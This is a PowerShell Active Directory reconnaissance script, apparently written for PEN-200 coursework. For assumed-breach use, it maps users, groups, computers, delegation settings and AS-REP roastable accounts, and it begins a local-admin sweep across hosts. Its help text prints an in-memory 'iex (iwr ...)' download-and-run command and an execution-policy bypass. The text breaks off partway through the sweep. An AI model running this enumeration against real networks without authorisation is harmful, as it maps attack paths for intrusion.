<#
.SYNOPSIS
    Comprehensive Active Directory Enumeration Script (PEN-200 Chapter 22).

.DESCRIPTION
    Self-contained AD enumeration covering every method from PEN-200 Ch. 22:
      - Domain info (PDC discovery, full LDAP path)
      - Users (full attributes, dormant detection, current-user profile)
      - Groups (with nested-group resolution)
      - Computers + OS
      - Local-admin spray (Find-LocalAdminAccess equivalent)
      - Session hunting (NetSessionEnum + PsLoggedOn fallback)
      - SPN enumeration (LDAP + setspn)
      - Object permissions / ACLs (find what current user has GenericAll/Write* on)
      - Domain shares + SYSVOL hunt + GPP cpassword decryption
      - Optional SharpHound collection (auto-detected, never downloaded)
      - Final HTML summary with prioritized findings

    Designed for assumed-breach: drop on target, run as the user you have,
    no external dependencies. Uses .NET / ADSI directly (no RSAT, no PowerView
    required - but uses PowerView automatically if available).

.NOTES
    Run with:    powershell -ep bypass -File .\Invoke-ADEnum.ps1
    Output:      %USERPROFILE%\Desktop\ADEnum_<timestamp>\
    No exploitation - read-only enumeration only.
#>

[CmdletBinding()]
param(
    [string]$OutputPath = "$env:USERPROFILE\Desktop\ADEnum_$(Get-Date -f yyyyMMdd_HHmmss)",
    [switch]$SkipLocalAdminSpray,
    [switch]$SkipSharpHound,
    [int]$DormantDays = 90,
    # Extra hosts to enumerate that aren't in AD (workgroup file servers, NAS, lab boxes).
    # Comma-separated or array, e.g.:  -ExtraHosts 'files-prod,nas01,10.10.1.20'
    [string[]]$ExtraHosts = @()
)

# ============================================================================
# SELF-INTEGRITY CHECK
# If the user transferred this file by piping Invoke-WebRequest output instead
# of using -OutFile (a common mistake), the file on disk will contain the
# PSObject dump ("Content : {60, 35, ...}", "Headers : {...}") rather than
# PowerShell source. Detect that and bail with a clear message.
# ============================================================================
try {
    $self = $MyInvocation.MyCommand.Path
    if ($self -and (Test-Path $self)) {
        $firstLines = Get-Content $self -TotalCount 20 -ErrorAction Stop
        $joined = $firstLines -join "`n"
        if ($joined -match '^\s*(StatusCode|Content|Headers|RawContent)\s*:') {
            Write-Host ""
            Write-Host "[FATAL] This file does NOT look like a PowerShell script." -ForegroundColor Red
            Write-Host "        It appears to be the dump of an Invoke-WebRequest response object." -ForegroundColor Red
            Write-Host ""
            Write-Host "        You probably ran something like:" -ForegroundColor Yellow
            Write-Host "          Invoke-WebRequest http://... | Out-File Invoke-ADEnum.ps1   # WRONG" -ForegroundColor Yellow
            Write-Host ""
            Write-Host "        Do this instead:" -ForegroundColor Green
            Write-Host "          Invoke-WebRequest http://10.x.x.x/Invoke-ADEnum.ps1 -OutFile Invoke-ADEnum.ps1" -ForegroundColor Green
            Write-Host "        Or to run in memory without touching disk:" -ForegroundColor Green
            Write-Host "          iex (iwr http://10.x.x.x/Invoke-ADEnum.ps1).Content" -ForegroundColor Green
            Write-Host ""
            exit 1
        }
        if ($joined -notmatch '<#' -and $joined -notmatch '^\s*\[CmdletBinding') {
            Write-Host "[WARN] Script does not start with the expected header. File may be corrupted." -ForegroundColor Yellow
        }
    }
} catch { }

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# ============================================================================
# OUTPUT / LOGGING HELPERS
# ============================================================================
$null = New-Item -ItemType Directory -Force -Path $OutputPath
$LogFile  = Join-Path $OutputPath 'enumeration.log'
$Findings = New-Object System.Collections.ArrayList
$Script:Summary = @{}

function Write-Banner {
    param([string]$Text)
    $bar = '=' * 78
    Write-Host ''
    Write-Host $bar -ForegroundColor Cyan
    Write-Host ("  " + $Text) -ForegroundColor Cyan
    Write-Host $bar -ForegroundColor Cyan
    Add-Content -Path $LogFile -Value "`r`n$bar`r`n  $Text`r`n$bar"
}
function Write-Step    { param($t) Write-Host "[*] $t" -ForegroundColor Yellow;     Add-Content $LogFile "[*] $t" }
function Write-Good    { param($t) Write-Host "[+] $t" -ForegroundColor Green;      Add-Content $LogFile "[+] $t" }
function Write-Info    { param($t) Write-Host "    $t" -ForegroundColor Gray;       Add-Content $LogFile "    $t" }
function Write-Fail    { param($t) Write-Host "[-] $t" -ForegroundColor DarkGray;   Add-Content $LogFile "[-] $t" }
function Write-Finding {
    param([string]$Severity, [string]$Text)
    $color = switch ($Severity) {
        'CRIT' { 'Red' }
        'HIGH' { 'Magenta' }
        'MED'  { 'Yellow' }
        default { 'White' }
    }
    Write-Host "[!] [$Severity] $Text" -ForegroundColor $color
    Add-Content $LogFile "[!] [$Severity] $Text"
    [void]$Findings.Add([pscustomobject]@{ Severity=$Severity; Finding=$Text })
}
function Save-Section {
    param([string]$Filename, $Content)
    $path = Join-Path $OutputPath $Filename
    if ($null -eq $Content) { return }
    $Content | Out-File -FilePath $path -Encoding UTF8 -Force
    Write-Info "Saved: $Filename"
}

# ============================================================================
# CORE LDAP / .NET ENUMERATION ENGINE (no external deps)
# ============================================================================
function Get-CurrentDomainObject {
    try   { [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain() }
    catch { $null }
}

function Invoke-LDAPSearch {
    <# Reusable LDAP search against the PDC. Returns SearchResultCollection. #>
    param(
        [Parameter(Mandatory)][string]$Filter,
        [string[]]$Properties,
        [string]$BaseDN
    )
    $pdc = $Script:Domain.PdcRoleOwner.Name
    if (-not $BaseDN) { $BaseDN = ([adsi]'').distinguishedName.ToString() }
    $entry    = New-Object System.DirectoryServices.DirectoryEntry("LDAP://$pdc/$BaseDN")
    $searcher = New-Object System.DirectoryServices.DirectorySearcher($entry, $Filter)
    $searcher.PageSize          = 1000
    $searcher.SecurityMasks     = [System.DirectoryServices.SecurityMasks]::Dacl
    if ($Properties) { $Properties | ForEach-Object { [void]$searcher.PropertiesToLoad.Add($_) } }
    return $searcher.FindAll()
}

function ConvertFrom-LDAPResult {
    <# Flatten an LDAP SearchResult.Properties into a clean PSCustomObject #>
    param([System.DirectoryServices.SearchResult]$Result)
    $obj = [ordered]@{}
    foreach ($name in $Result.Properties.PropertyNames) {
        $vals = $Result.Properties[$name]
        if ($vals.Count -eq 1) { $obj[$name] = $vals[0] } else { $obj[$name] = @($vals) }
    }
    [pscustomobject]$obj
}

function Convert-AdsLargeInt {
    param($val)
    if (-not $val -or $val -eq 0 -or $val -eq 9223372036854775807) { return $null }
    try { [DateTime]::FromFileTimeUtc([Int64]$val) } catch { $null }
}

function ConvertTo-SidString {
    param([byte[]]$bytes)
    try { (New-Object System.Security.Principal.SecurityIdentifier($bytes,0)).Value }
    catch { $null }
}

function Resolve-SidToName {
    param([string]$sid)
    try {
        $obj = New-Object System.Security.Principal.SecurityIdentifier($sid)
        $obj.Translate([System.Security.Principal.NTAccount]).Value
    } catch { $sid }
}

# ============================================================================
# 0. BANNER + ENVIRONMENT
# ============================================================================
Write-Banner "AD ENUMERATION CYCLE  --  PEN-200 Ch.22"
Write-Info "Output directory : $OutputPath"
Write-Info "Run as user      : $env:USERDOMAIN\$env:USERNAME"
Write-Info "Host             : $env:COMPUTERNAME"
Write-Info "Time             : $(Get-Date)"

# Detect optional helpers
$PowerViewPath = @(
    'C:\Tools\PowerView.ps1',
    "$env:USERPROFILE\Downloads\PowerView.ps1",
    '.\PowerView.ps1'
) | Where-Object { Test-Path $_ } | Select-Object -First 1
if ($PowerViewPath) { Write-Good "PowerView found at $PowerViewPath (will use where helpful)"; Import-Module $PowerViewPath -DisableNameChecking }
else                { Write-Fail "PowerView not found - using built-in .NET methods" }

$PsLoggedOnPath = @(
    'C:\Tools\PSTools\PsLoggedon.exe',
    'C:\Tools\PSTools\PsLoggedon64.exe',
    "$env:USERPROFILE\Downloads\PsLoggedon.exe",
    '.\PsLoggedon.exe'
) | Where-Object { Test-Path $_ } | Select-Object -First 1
if ($PsLoggedOnPath) { Write-Good "PsLoggedOn found at $PsLoggedOnPath" } else { Write-Fail "PsLoggedOn not found - sessions limited" }

$SharpHoundPath = @(
    'C:\Tools\SharpHound.ps1',
    'C:\Tools\Sharphound.ps1',
    "$env:USERPROFILE\Downloads\SharpHound.ps1",
    "$env:USERPROFILE\Downloads\Sharphound.ps1",
    '.\SharpHound.ps1',
    '.\Sharphound.ps1'
) | Where-Object { Test-Path $_ } | Select-Object -First 1
if ($SharpHoundPath) { Write-Good "SharpHound found at $SharpHoundPath" } else { Write-Fail "SharpHound not found - skipping automated graph collection" }

# ============================================================================
# 1. DOMAIN INFORMATION (PDC, DN, LDAP path)  -- 22.2.2
# ============================================================================
Write-Banner "1. DOMAIN INFORMATION"
$Script:Domain = Get-CurrentDomainObject
if (-not $Script:Domain) {
    Write-Finding 'CRIT' "Could not obtain domain context. Are we joined to a domain?"
    exit 1
}
$pdc       = $Script:Domain.PdcRoleOwner.Name
$forestObj = [System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()
$baseDN    = ([adsi]'').distinguishedName.ToString()
$ldapPath  = "LDAP://$pdc/$baseDN"

Write-Good "Forest                       : $($forestObj.Name)"
Write-Good "Domain                       : $($Script:Domain.Name)"
Write-Good "Base DN                      : $baseDN"
Write-Good "Full LDAP path               : $ldapPath"
Write-Info "Domain mode                  : $($Script:Domain.DomainModeLevel)"
Write-Info "Forest mode                  : $($forestObj.ForestModeLevel)"
Write-Info "Children                     : $($Script:Domain.Children -join ', ')"
Write-Info "All DCs in this domain       : $($Script:Domain.DomainControllers -join ', ')"
Write-Info "All Global Catalogs          : $($forestObj.GlobalCatalogs -join ', ')"
Write-Info "Sites                        : $(($forestObj.Sites | ForEach-Object Name) -join ', ')"

# Full FSMO role enumeration (book pg.711 mentions PDC; we list all 5 for thoroughness)
Write-Step "FSMO role holders:"
Write-Good "  PDC Emulator                 : $($Script:Domain.PdcRoleOwner.Name)"
Write-Good "  RID Master                   : $($Script:Domain.RidRoleOwner.Name)"
Write-Good "  Infrastructure Master        : $($Script:Domain.InfrastructureRoleOwner.Name)"
Write-Good "  Schema Master                : $($forestObj.SchemaRoleOwner.Name)"
Write-Good "  Domain Naming Master         : $($forestObj.NamingRoleOwner.Name)"

# Domain Trusts
Write-Step "Domain trusts:"
$trusts = @()
try {
    $trusts = $Script:Domain.GetAllTrustRelationships() | ForEach-Object {
        [pscustomobject]@{ Source=$_.SourceName; Target=$_.TargetName; Direction=$_.TrustDirection; Type=$_.TrustType }
    }
    if ($trusts.Count -eq 0) { Write-Info "  (none)" }
    else { $trusts | ForEach-Object { Write-Good "  $($_.Source) -> $($_.Target)  ($($_.Direction), $($_.Type))" } }
} catch { Write-Info "  (could not enumerate)" }

$domainOut = [ordered]@{
    Forest = $forestObj.Name
    Domain = $Script:Domain.Name
    BaseDN = $baseDN
    DCs    = @($Script:Domain.DomainControllers | ForEach-Object Name)
    Sites  = @($forestObj.Sites | ForEach-Object Name)
    FSMO   = [ordered]@{
        PdcEmulator           = $Script:Domain.PdcRoleOwner.Name
        RidMaster             = $Script:Domain.RidRoleOwner.Name
        InfrastructureMaster  = $Script:Domain.InfrastructureRoleOwner.Name
        SchemaMaster          = $forestObj.SchemaRoleOwner.Name
        DomainNamingMaster    = $forestObj.NamingRoleOwner.Name
    }
    Trusts = $trusts
}
Save-Section '01_domain.json' ($domainOut | ConvertTo-Json -Depth 4)

# net.exe parallel section (book pg.707-709 starts here)
Write-Step "Running native net.exe commands (book section 22.2.1)..."
$netOut = New-Object System.Text.StringBuilder
[void]$netOut.AppendLine("===== net user /domain =====")
[void]$netOut.AppendLine((& net.exe user /domain 2>&1 | Out-String))
[void]$netOut.AppendLine("===== net group /domain =====")
[void]$netOut.AppendLine((& net.exe group /domain 2>&1 | Out-String))
[void]$netOut.AppendLine("===== net localgroup =====")
[void]$netOut.AppendLine((& net.exe localgroup 2>&1 | Out-String))
[void]$netOut.AppendLine("===== net accounts /domain =====")
[void]$netOut.AppendLine((& net.exe accounts /domain 2>&1 | Out-String))
[void]$netOut.AppendLine("===== net view /domain =====")
[void]$netOut.AppendLine((& net.exe view /domain 2>&1 | Out-String))
[void]$netOut.AppendLine("===== net user $env:USERNAME /domain =====")
[void]$netOut.AppendLine((& net.exe user $env:USERNAME /domain 2>&1 | Out-String))
Save-Section '01_net_exe.txt' $netOut.ToString()
Write-Info "  Saved native net.exe output (parallel verification of LDAP results)"

# ============================================================================
# 2. USERS (full attributes, dormant detection, current-user profile)  -- 22.2.x
# ============================================================================
Write-Banner "2. USER ENUMERATION"
Write-Step "Querying samAccountType=805306368 (all user objects)..."
$userProps = @('samaccountname','cn','displayname','description','memberof','useraccountcontrol',
               'admincount','pwdlastset','lastlogon','lastlogontimestamp','whencreated','whenchanged',
               'serviceprincipalname','objectsid','distinguishedname','primarygroupid','accountexpires',
               'badpwdcount','logoncount','scriptpath','homedirectory','mail')
$userResults = Invoke-LDAPSearch -Filter '(samAccountType=805306368)' -Properties $userProps

$users = foreach ($r in $userResults) {
    $u = ConvertFrom-LDAPResult $r
    [pscustomobject]@{
        Username          = $u.samaccountname
        DisplayName       = $u.displayname
        Description       = $u.description
        Enabled           = -not ([Int64]$u.useraccountcontrol -band 0x2)
        AdminCount        = [int]($u.admincount -as [int])
        PwdLastSet        = Convert-AdsLargeInt $u.pwdlastset
        LastLogonTime     = Convert-AdsLargeInt ($u.lastlogontimestamp)
        SPN               = if ($u.serviceprincipalname) { @($u.serviceprincipalname) -join '; ' } else { '' }
        SID               = ConvertTo-SidString $u.objectsid
        DN                = $u.distinguishedname
        MemberOf          = if ($u.memberof) { @($u.memberof) -join '; ' } else { '' }
        UAC_Raw           = [Int64]$u.useraccountcontrol
        WhenCreated       = $u.whencreated
        WhenChanged       = $u.whenchanged
        ScriptPath        = $u.scriptpath
        HomeDirectory     = $u.homedirectory
        Mail              = $u.mail
        BadPwdCount       = $u.badpwdcount
        LogonCount        = $u.logoncount
    }
}

Write-Good "Total users found: $($users.Count)"
Save-Section '02_users_full.csv'   ($users | ConvertTo-Csv -NoTypeInformation)
Save-Section '02_users_summary.txt' ($users | Format-Table Username,Enabled,AdminCount,LastLogonTime,PwdLastSet,SPN -AutoSize | Out-String)

# Highlight: privileged users (admincount=1)
$privUsers = $users | Where-Object { $_.AdminCount -eq 1 }
Write-Step "Privileged users (admincount=1):"
$privUsers | ForEach-Object { Write-Good "  $($_.Username) -- $($_.MemberOf)" }
Save-Section '02_users_privileged.txt' ($privUsers | Format-List | Out-String)
foreach ($p in $privUsers) {
    if ($p.Username -ne 'krbtgt' -and $p.Username -ne 'Administrator') {
        Write-Finding 'HIGH' "Privileged account: $($p.Username)  (AdminCount=1)"
    }
}

# UAC-based findings (AS-REP roast, unconstrained/constrained delegation, weak settings)
$UAC_FLAGS = @{
    'DISABLED'              = 0x2
    'PASSWD_NOTREQD'        = 0x20
    'DONT_EXPIRE_PASSWORD'  = 0x10000
    'TRUSTED_FOR_DELEGATION'= 0x80000   # Unconstrained delegation
    'NOT_DELEGATED'         = 0x100000
    'USE_DES_KEY_ONLY'      = 0x200000
    'DONT_REQ_PREAUTH'      = 0x400000  # AS-REP roastable
    'PASSWORD_EXPIRED'      = 0x800000
    'TRUSTED_TO_AUTH_FOR_DELEGATION' = 0x1000000  # Constrained delegation w/ protocol transition
}
Write-Step "Scanning UAC flags for attack-relevant settings..."
$uacHits = New-Object System.Collections.ArrayList
foreach ($u in $users) {
    if ($u.UAC_Raw -band $UAC_FLAGS['DONT_REQ_PREAUTH']) {
        Write-Finding 'CRIT' "AS-REP roastable user (no pre-auth required): $($u.Username)"
        [void]$uacHits.Add("$($u.Username): AS-REP roastable (DONT_REQ_PREAUTH)")
    }
    if ($u.UAC_Raw -band $UAC_FLAGS['TRUSTED_FOR_DELEGATION']) {
        Write-Finding 'HIGH' "Unconstrained delegation: $($u.Username)"
        [void]$uacHits.Add("$($u.Username): TRUSTED_FOR_DELEGATION (unconstrained delegation)")
    }
    if ($u.UAC_Raw -band $UAC_FLAGS['TRUSTED_TO_AUTH_FOR_DELEGATION']) {
        Write-Finding 'HIGH' "Constrained delegation w/ protocol transition: $($u.Username)"
        [void]$uacHits.Add("$($u.Username): TRUSTED_TO_AUTH_FOR_DELEGATION")
    }
    if ($u.UAC_Raw -band $UAC_FLAGS['PASSWD_NOTREQD']) {
        Write-Finding 'HIGH' "Password not required: $($u.Username)"
        [void]$uacHits.Add("$($u.Username): PASSWD_NOTREQD")
    }
    if ($u.UAC_Raw -band $UAC_FLAGS['DONT_EXPIRE_PASSWORD']) {
        [void]$uacHits.Add("$($u.Username): DONT_EXPIRE_PASSWORD")
    }
}
# NOTE: computer-account delegation check is deferred until after section 4 (where $computers is populated)
Save-Section '02_users_uac_findings.txt' ($uacHits -join "`r`n")

# Highlight: dormant users
$cutoff = (Get-Date).AddDays(-$DormantDays)
$dormant = $users | Where-Object { $_.LastLogonTime -and $_.LastLogonTime -lt $cutoff -and $_.Enabled }
Write-Step "Dormant users (no logon for >${DormantDays} days):"
$dormant | ForEach-Object { Write-Info "  $($_.Username)  last=$($_.LastLogonTime)" }
Save-Section '02_users_dormant.txt' ($dormant | Format-Table Username,LastLogonTime,PwdLastSet -AutoSize | Out-String)

# Stale-password users
$stalePwd = $users | Where-Object { $_.PwdLastSet -and $_.PwdLastSet -lt $cutoff -and $_.Enabled }
Save-Section '02_users_stale_password.txt' ($stalePwd | Format-Table Username,PwdLastSet,LastLogonTime -AutoSize | Out-String)

# Profile current user
Write-Step "Profile of current user ($env:USERNAME):"
$me = $users | Where-Object { $_.Username -eq $env:USERNAME }
if ($me) {
    Write-Good ("  DN          : " + $me.DN)
    Write-Good ("  SID         : " + $me.SID)
    Write-Good ("  AdminCount  : " + $me.AdminCount)
    Write-Good ("  MemberOf    : " + $me.MemberOf)
    Save-Section '02_users_me.txt' ($me | Format-List | Out-String)
}

# ============================================================================
# 3. GROUPS + NESTED RESOLUTION  -- 22.2.2, 22.2.4
# ============================================================================
Write-Banner "3. GROUP ENUMERATION (with nested resolution)"
Write-Step "Querying objectClass=group..."
$groupProps = @('samaccountname','cn','description','member','memberof','grouptype','admincount','distinguishedname','objectsid')
$groupResults = Invoke-LDAPSearch -Filter '(objectClass=group)' -Properties $groupProps
$groups = foreach ($r in $groupResults) {
    $g = ConvertFrom-LDAPResult $r
    [pscustomobject]@{
        Name        = $g.samaccountname
        CN          = $g.cn
        Description = $g.description
        MemberCount = if ($g.member) { @($g.member).Count } else { 0 }
        Members     = if ($g.member) { @($g.member) -join '; ' } else { '' }
        AdminCount  = [int]($g.admincount -as [int])
        DN          = $g.distinguishedname
        SID         = ConvertTo-SidString $g.objectsid
    }
}
Write-Good "Total groups: $($groups.Count)"
Save-Section '03_groups_full.csv'    ($groups | ConvertTo-Csv -NoTypeInformation)
Save-Section '03_groups_summary.txt' ($groups | Format-Table Name,MemberCount,AdminCount,Description -AutoSize | Out-String)

# High-value groups - recursive membership
$hvGroupNames = @(
    'Domain Admins','Enterprise Admins','Schema Admins','Administrators',
    'Account Operators','Backup Operators','Server Operators','Print Operators',
    'DnsAdmins','Group Policy Creator Owners','Protected Users','Cert Publishers',
    'Remote Desktop Users','Distributed COM Users','Hyper-V Administrators'
)
function Resolve-GroupMembersRecursive {
    param([string]$GroupDN, [System.Collections.Generic.HashSet[string]]$Seen)
    if (-not $Seen) { $Seen = New-Object System.Collections.Generic.HashSet[string] }
    if (-not $Seen.Add($GroupDN)) { return @() }
    $g = $groups | Where-Object { $_.DN -eq $GroupDN } | Select-Object -First 1
    if (-not $g) { return @() }
    $out = @()
    foreach ($mDN in ($g.Members -split '; ' | Where-Object { $_ })) {
        $sub = $groups | Where-Object { $_.DN -eq $mDN } | Select-Object -First 1
        if ($sub) {
            $out += "[GROUP] $($sub.Name)"
            $out += Resolve-GroupMembersRecursive $sub.DN $Seen | ForEach-Object { "  $_" }
        } else {
            $u = $users | Where-Object { $_.DN -eq $mDN } | Select-Object -First 1
            if ($u) { $out += "[USER ] $($u.Username)" } else { $out += "[OBJ  ] $mDN" }
        }
    }
    return $out
}
Write-Step "Recursive membership of high-value groups:"
$nestedOut = New-Object System.Text.StringBuilder
foreach ($hv in $hvGroupNames) {
    $g = $groups | Where-Object { $_.Name -eq $hv } | Select-Object -First 1
    if (-not $g) { continue }
    [void]$nestedOut.AppendLine("==== $hv ====")
    Write-Good $hv
    $members = Resolve-GroupMembersRecursive $g.DN
    foreach ($m in $members) {
        Write-Info "    $m"
        [void]$nestedOut.AppendLine("    $m")
    }
    if ($g.MemberCount -gt 0 -and ($hv -eq 'Domain Admins' -or $hv -eq 'Enterprise Admins' -or $hv -eq 'Schema Admins')) {
        Write-Finding 'HIGH' "$hv has $($g.MemberCount) direct members - prime targets"
    }
}
Save-Section '03_groups_high_value_nested.txt' $nestedOut.ToString()

# --- NEW: walk every CUSTOM group that contains other groups (book pg.721-722 scenario) ---
# Identify nested groups: a group is "nested" if any of its members is another group object
Write-Step "Detecting groups with nested-group membership (custom department-style nesting)..."
$nestedGroups = New-Object System.Collections.ArrayList
foreach ($g in $groups) {
    if ($g.MemberCount -eq 0) { continue }
    if ($hvGroupNames -contains $g.Name) { continue }  # already covered above
    $hasNestedGroup = $false
    foreach ($mDN in ($g.Members -split '; ' | Where-Object { $_ })) {
        if ($groups | Where-Object { $_.DN -eq $mDN }) { $hasNestedGroup = $true; break }
    }
    if ($hasNestedGroup) { [void]$nestedGroups.Add($g) }
}
Write-Good "Groups containing nested group(s): $($nestedGroups.Count)"
$customNestedOut = New-Object System.Text.StringBuilder
foreach ($g in $nestedGroups) {
    Write-Good "  $($g.Name)"
    [void]$customNestedOut.AppendLine("==== $($g.Name) ====")
    $members = Resolve-GroupMembersRecursive $g.DN
    $depth = 0
    foreach ($m in $members) {
        # Indent already added by recursive function
        Write-Info "    $m"
        [void]$customNestedOut.AppendLine("    $m")
        if ($m.StartsWith('  ')) { $depth = [Math]::Max($depth, ($m.Length - $m.TrimStart().Length) / 2) }
    }
    Write-Finding 'MED' "Nested group: $($g.Name) (depth $($depth + 1)) - re-enumerate from effective members"
}
Save-Section '03_groups_custom_nested.txt' $customNestedOut.ToString()

# --- NEW: build a reverse-membership map and compute EFFECTIVE group membership for every user ---
# In AD, if Group B is a member of Group A, then B's members effectively inherit A's permissions.
# So walk UP the chain: my direct groups -> groups containing those groups -> ...
function Get-EffectiveGroups {
    param([string]$ObjectDN, [System.Collections.Generic.HashSet[string]]$Seen)
    if (-not $Seen) { $Seen = New-Object System.Collections.Generic.HashSet[string] }
    $result = New-Object System.Collections.ArrayList
    foreach ($g in $groups) {
        if ($g.Members -match [Regex]::Escape($ObjectDN)) {
            if (-not $Seen.Add($g.DN)) { continue }
            [void]$result.Add($g)
            # Recurse: any group that contains THIS group, my object is effectively in too
            foreach ($parent in (Get-EffectiveGroups $g.DN $Seen)) {
                [void]$result.Add($parent)
            }
        }
    }
    return $result
}
Write-Step "Computing EFFECTIVE group membership for current user (direct + via nesting)..."
$myDN = $me.DN
$myDirectGroups   = @($groups | Where-Object { $_.Members -match [Regex]::Escape($myDN) })
$myEffectiveGroups = @(Get-EffectiveGroups $myDN)
$myIndirectGroups  = @($myEffectiveGroups | Where-Object { $myDirectGroups.DN -notcontains $_.DN })

Write-Good "  Direct group memberships    : $($myDirectGroups.Count)"
$myDirectGroups | ForEach-Object { Write-Info "    [DIRECT  ] $($_.Name)" }
Write-Good "  Indirect (via nesting)      : $($myIndirectGroups.Count)"
$myIndirectGroups | ForEach-Object {
    Write-Info "    [INDIRECT] $($_.Name)"
    if ($hvGroupNames -contains $_.Name) {
        Write-Finding 'CRIT' "Current user is INDIRECT member of $($_.Name) via group nesting!"
    }
}
Save-Section '03_groups_my_effective.txt' (
    "Direct:`r`n"   + (($myDirectGroups   | ForEach-Object { "  $($_.Name)" }) -join "`r`n") +
    "`r`n`r`nIndirect (via nesting):`r`n" + (($myIndirectGroups | ForEach-Object { "  $($_.Name)" }) -join "`r`n")
)

# Re-use the original $myGroups (direct) for legacy code below, but also keep $myEffectiveGroups
$myGroups = $myDirectGroups
foreach ($g in $myDirectGroups) {
    if ($hvGroupNames -contains $g.Name) {
        Write-Finding 'CRIT' "Current user is DIRECT member of $($g.Name)!"
    }
}

# --- NEW: for every user, compute effective group count (catches users who are DA via nesting) ---
# NOTE: We deliberately avoid the `Where-Object Prop -op Value` shorthand here because $_.DN
# inside that shorthand gets interpreted in the cmdlet's pipeline scope (always evaluates to
# the iteration variable's DN), silently making $g.DN -eq $g.DN always-true. Use explicit blocks.
Write-Step "Scanning all users for effective membership in high-value groups via nesting..."
foreach ($u in $users) {
    if (-not $u.DN) { continue }
    $userDN = $u.DN
    $eff    = @(Get-EffectiveGroups $userDN)
    $effHV  = @($eff | Where-Object { $hvGroupNames -contains $_.Name })
    if ($effHV.Count -eq 0) { continue }
    $indirectHV = @()
    foreach ($hvg in $effHV) {
        $hvgDN = $hvg.DN
        $groupRecord = $groups | Where-Object { $_.DN -eq $hvgDN } | Select-Object -First 1
        if ($groupRecord -and ($groupRecord.Members -match [Regex]::Escape($userDN))) {
            # direct member of this HV group - already handled elsewhere
        } else {
            $indirectHV += $hvg
        }
    }
    if ($indirectHV.Count -gt 0) {
        Write-Finding 'CRIT' "User '$($u.Username)' is INDIRECT member of: $(($indirectHV.Name) -join ', ') via group nesting"
    }
}

# ============================================================================
# 4. COMPUTERS + OPERATING SYSTEMS  -- 22.3.1
# ============================================================================
Write-Banner "4. COMPUTER + OS ENUMERATION"
$compProps = @('dnshostname','samaccountname','operatingsystem','operatingsystemversion','operatingsystemservicepack',
               'lastlogontimestamp','useraccountcontrol','distinguishedname','serviceprincipalname','objectsid','description')
$compResults = Invoke-LDAPSearch -Filter '(objectCategory=computer)' -Properties $compProps
$computers = foreach ($r in $compResults) {
    $c = ConvertFrom-LDAPResult $r
    $isDC = ([Int64]$c.useraccountcontrol -band 0x2000) -ne 0
    [pscustomobject]@{
        HostName       = $c.dnshostname
        SAM            = $c.samaccountname
        OS             = $c.operatingsystem
        OSVersion      = $c.operatingsystemversion
        ServicePack    = $c.operatingsystemservicepack
        IsDomainController = $isDC
        LastLogon      = Convert-AdsLargeInt $c.lastlogontimestamp
        Description    = $c.description
        SPNs           = if ($c.serviceprincipalname) { @($c.serviceprincipalname) -join '; ' } else { '' }
        DN             = $c.distinguishedname
        SID            = ConvertTo-SidString $c.objectsid
    }
}
Write-Good "Total computers: $($computers.Count)"
$computers | Sort-Object OS | Format-Table HostName,OS,OSVersion,IsDomainController,LastLogon -AutoSize | Out-Host
Save-Section '04_computers_full.csv'   ($computers | ConvertTo-Csv -NoTypeInformation)
Save-Section '04_computers_summary.txt' ($computers | Format-Table HostName,OS,OSVersion,IsDomainController,LastLogon -AutoSize | Out-String)

# Flag old OS versions
foreach ($c in $computers) {
    if ($c.OS -match 'Windows 7|Windows 8|Server 2003|Server 2008|Windows XP|Vista') {
        Write-Finding 'HIGH' "Legacy OS found: $($c.HostName) running '$($c.OS)'"
    }
}

# Resolve DC hostnames to IPs
$dcs = $computers | Where-Object { $_.IsDomainController }
foreach ($d in $dcs) {
    try { $ip = ([System.Net.Dns]::GetHostAddresses($d.HostName) | Where-Object AddressFamily -eq 'InterNetwork')[0].IPAddressToString } catch { $ip = '?' }
    Write-Good "DC: $($d.HostName)  ($ip)"
}

# Computer-account delegation check (deferred from section 2 until $computers is populated)
Write-Step "Scanning computer accounts for delegation flags..."
foreach ($c in $computers) {
    $compEntry = $compResults | Where-Object { $_.Properties['distinguishedname'][0] -eq $c.DN } | Select-Object -First 1
    if (-not $compEntry) { continue }
    $uac = [Int64]$compEntry.Properties['useraccountcontrol'][0]
    $displayName = if ($c.HostName) { $c.HostName } else { $c.SAM }
    if (($uac -band $UAC_FLAGS['TRUSTED_FOR_DELEGATION']) -and (-not $c.IsDomainController)) {
        Write-Finding 'CRIT' "Unconstrained delegation on computer: $displayName - capture TGTs after compromise"
        [void]$uacHits.Add("${displayName}: TRUSTED_FOR_DELEGATION (unconstrained, non-DC)")
    }
    if ($uac -band $UAC_FLAGS['TRUSTED_TO_AUTH_FOR_DELEGATION']) {
        Write-Finding 'HIGH' "Constrained delegation (w/ protocol transition) on computer: $displayName"
        [void]$uacHits.Add("${displayName}: TRUSTED_TO_AUTH_FOR_DELEGATION")
    }
}
# Re-save the UAC findings file with the additions
Save-Section '02_users_uac_findings.txt' ($uacHits -join "`r`n")

# ============================================================================
# 5. LOCAL ADMIN SPRAY (Find-LocalAdminAccess equivalent)  -- 22.3.2
#
# Uses the technique from the book pg.728: OpenSCManager(host, NULL, SC_MANAGER_ALL_ACCESS).
# This RPC call requires actual local administrator on the target. It does NOT suffer
# from the SMB-loopback false-positive that Test-Path \\<self>\C$ does when running on the
# target machine itself.
# ============================================================================
if (-not $SkipLocalAdminSpray) {
    Write-Banner "5. LOCAL ADMIN SPRAY (OpenSCManager-based, book pg.728)"

    $scmType = @'
using System;
using System.Runtime.InteropServices;
public class SCM {
    [DllImport("advapi32.dll", EntryPoint = "OpenSCManagerW", ExactSpelling = true,
               CharSet = CharSet.Unicode, SetLastError = true)]
    public static extern IntPtr OpenSCManagerW(string machineName, string databaseName, uint dwAccess);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool CloseServiceHandle(IntPtr hSCObject);
}
'@
    if (-not ('SCM' -as [type])) { Add-Type -TypeDefinition $scmType }

    function Test-LocalAdminViaSCM {
        # Open SCM with SC_MANAGER_ALL_ACCESS (0xF003F). Requires admin token.
        # Returns: $true if we have local admin on the target, $false otherwise.
        param([string]$ComputerName)
        $h = [SCM]::OpenSCManagerW("\\$ComputerName", "ServicesActive", 0xF003F)
        if ($h -ne [IntPtr]::Zero) {
            [void][SCM]::CloseServiceHandle($h)
            return $true
        }
        return $false
    }

    Write-Step "Probing SCM with SC_MANAGER_ALL_ACCESS on $($computers.Count) computers..."
    $adminBoxes = @()
    foreach ($c in $computers) {
        if (-not $c.HostName) { continue }
        $hit = $false
